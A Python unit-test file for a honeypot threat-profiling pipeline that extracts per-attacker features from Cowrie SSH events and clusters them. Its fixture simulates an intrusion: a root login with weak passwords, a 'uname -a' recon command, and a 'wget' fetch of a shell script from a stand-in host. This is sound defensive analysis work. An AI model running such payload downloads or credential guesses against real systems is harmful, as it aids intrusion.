"""Unit and integration tests for the honeypot threat profiling pipeline."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from src.features import FEATURE_COLUMNS, extract_actor_features, load_cowrie_events
from src.profile_actors import run_pipeline


class ThreatProfilingPipelineTests(unittest.TestCase):
    def test_feature_extraction_counts_and_ratios(self) -> None:
        events = [
            {
                "eventid": "cowrie.session.connect",
                "timestamp": "2026-11-15T00:00:00Z",
                "src_ip": "10.0.0.1",
                "session": "s1",
            },
            {
                "eventid": "cowrie.login.failed",
                "timestamp": "2026-11-15T00:00:01Z",
                "src_ip": "10.0.0.1",
                "session": "s1",
                "username": "root",
                "password": "123",
            },
            {
                "eventid": "cowrie.login.success",
                "timestamp": "2026-11-15T00:00:02Z",
                "src_ip": "10.0.0.1",
                "session": "s1",
                "username": "root",
                "password": "toor",
            },
            {
                "eventid": "cowrie.command.input",
                "timestamp": "2026-11-15T00:00:04Z",
                "src_ip": "10.0.0.1",
                "session": "s1",
                "input": "uname -a",
            },
            {
                "eventid": "cowrie.command.input",
                "timestamp": "2026-11-15T00:00:06Z",
                "src_ip": "10.0.0.1",
                "session": "s1",
                "input": "wget http://example.com/a.sh",
            },
            {
                "eventid": "cowrie.session.file_download",
                "timestamp": "2026-11-15T00:00:07Z",
                "src_ip": "10.0.0.1",
                "session": "s1",
                "url": "http://example.com/a.sh",
            },
            {
                "eventid": "cowrie.session.closed",
                "timestamp": "2026-11-15T00:00:10Z",
                "src_ip": "10.0.0.1",
                "session": "s1",
                "duration": 10.0,
            },
        ]
        df = extract_actor_features(events)
        self.assertEqual(len(df), 1)
        row = df.iloc[0]
        self.assertEqual(row["src_ip"], "10.0.0.1")
        self.assertEqual(row["login_attempts"], 2)
        self.assertEqual(row["failed_logins"], 1)
        self.assertEqual(row["success_logins"], 1)
        self.assertAlmostEqual(row["login_success_rate"], 0.5)
        self.assertEqual(row["command_count"], 2)
        self.assertEqual(row["download_count"], 1)
        self.assertAlmostEqual(row["recon_cmd_ratio"], 0.5)
        self.assertAlmostEqual(row["malware_cmd_ratio"], 0.5)
        for col in FEATURE_COLUMNS:
            self.assertIn(col, df.columns)

    def test_load_json_array_and_end_to_end_pipeline(self) -> None:
        sample_events = load_cowrie_events(PROJECT_ROOT / "data" / "cowrie_sample.json")
        self.assertGreater(len(sample_events), 100)

        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)
            json_array_file = tmp_path / "sample.json"
            json_array_file.write_text(json.dumps(sample_events), encoding="utf-8")

            processed_dir = tmp_path / "processed"
            outputs_dir = tmp_path / "outputs"
            result = run_pipeline(
                input_path=json_array_file,
                processed_dir=processed_dir,
                outputs_dir=outputs_dir,
                k_min=2,
                k_max=6,
            )

            self.assertEqual(result["n_actors"], 66)
            self.assertGreaterEqual(result["best_k"], 2)
            expected_files = [
                processed_dir / "actor_features.csv",
                outputs_dir / "kmeans_evaluation.csv",
                outputs_dir / "kmeans_elbow_silhouette.png",
                outputs_dir / "pca_clusters.png",
                outputs_dir / "tsne_clusters.png",
                outputs_dir / "actor_profiles.csv",
                outputs_dir / "cluster_summary.csv",
                outputs_dir / "cluster_summary.md",
            ]
            for fpath in expected_files:
                self.assertTrue(fpath.exists(), f"Missing output: {fpath}")
                self.assertGreater(fpath.stat().st_size, 0, f"Empty output: {fpath}")


if __name__ == "__main__":
    unittest.main()
